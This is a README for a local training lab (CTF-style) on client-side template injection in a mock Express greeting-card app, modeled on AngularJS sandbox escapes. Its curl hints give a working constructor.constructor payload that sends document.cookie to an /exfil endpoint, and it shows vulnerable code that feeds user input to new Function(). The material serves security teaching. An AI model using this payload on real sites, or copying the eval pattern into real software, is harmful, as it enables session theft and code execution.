# Client-Side Template Injection — Easy

**Category:** 03-xss
**Stack:** Node.js / Express / jsdom (admin bot)
**Difficulty:** Easy — zero sandboxing on expression evaluation

## Real-World Context

This is a genuinely different bug class from every other lab in this
category — there's no HTML injection, no sanitizer, no innerHTML sink
at all. GreetMe's `{{expression}}` templating is modeled directly on
the real, well-documented history of AngularJS 1.x client-side
template injection: the framework evaluated `{{...}}` expressions as
live JavaScript, assuming that was safely "sandboxed" from the rest of
the page. It wasn't, and the resulting cat-and-mouse game of sandbox
escapes and patches across AngularJS versions is one of the most
studied vulnerability histories in client-side web security.

## Objective

GreetMe evaluates `{{...}}` in your card message with zero
restriction. Reach JavaScript's `Function` constructor via the classic
`constructor.constructor` trick and call `fetch()`.

Flag: `FLAG{client_side_template_injection_easy_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 11601
```

Visit: `http://localhost:11601`

## Tools to Use

- **Burp Suite** (Repeater) — save a message, view the card's source to
  see MiniTemplate's evaluation code
- **curl** — set the payload and trigger/poll the review

## Hints

1. View `/card`'s source — `{{...}}` blocks get passed straight into
   `new Function()`. Whatever's inside runs as real JavaScript.
2. Every object in JavaScript has a `.constructor` property pointing
   to the function that created it. A function's own `.constructor` is
   the `Function` constructor itself — which can build and immediately
   execute a brand new function from a string.
3. `constructor.constructor("<code>")()` — builds a function whose
   body is your code, then calls it immediately.

## Curl Hints

```bash
PAYLOAD="{{constructor.constructor(\"fetch('/exfil?stolen='+document.cookie)\")()}}"

curl -s -X POST http://localhost:11601/render --data-urlencode "message=$PAYLOAD"

curl -s http://localhost:11601/flag-for-review
sleep 2
curl -s http://localhost:11601/check-solve
```

## What's Actually Happening (read after solving)

```js
function renderTemplate(scopeObj, template) {
  return template.replace(/\{\{(.*?)\}\}/g, function(_, expr) {
    var fn = new Function('scope', 'with(scope){return (' + expr + ')}');  // 🚨
    return String(fn(scopeObj));
  });
}
```

There is no real sandbox here — `new Function()` compiles and runs
genuine JavaScript, with access to everything JavaScript can normally
reach. The `with(scope)` wrapper only affects which variable names
resolve to scope properties first; it does nothing to restrict what
expressions can otherwise access. Real client-side template engines
either don't evaluate arbitrary expressions at all (pure
string-interpolation only, no code execution), or implement genuine
AST-based expression parsing that explicitly disallows property access
chains like `constructor` — never literal `eval`-family execution of
untrusted strings.
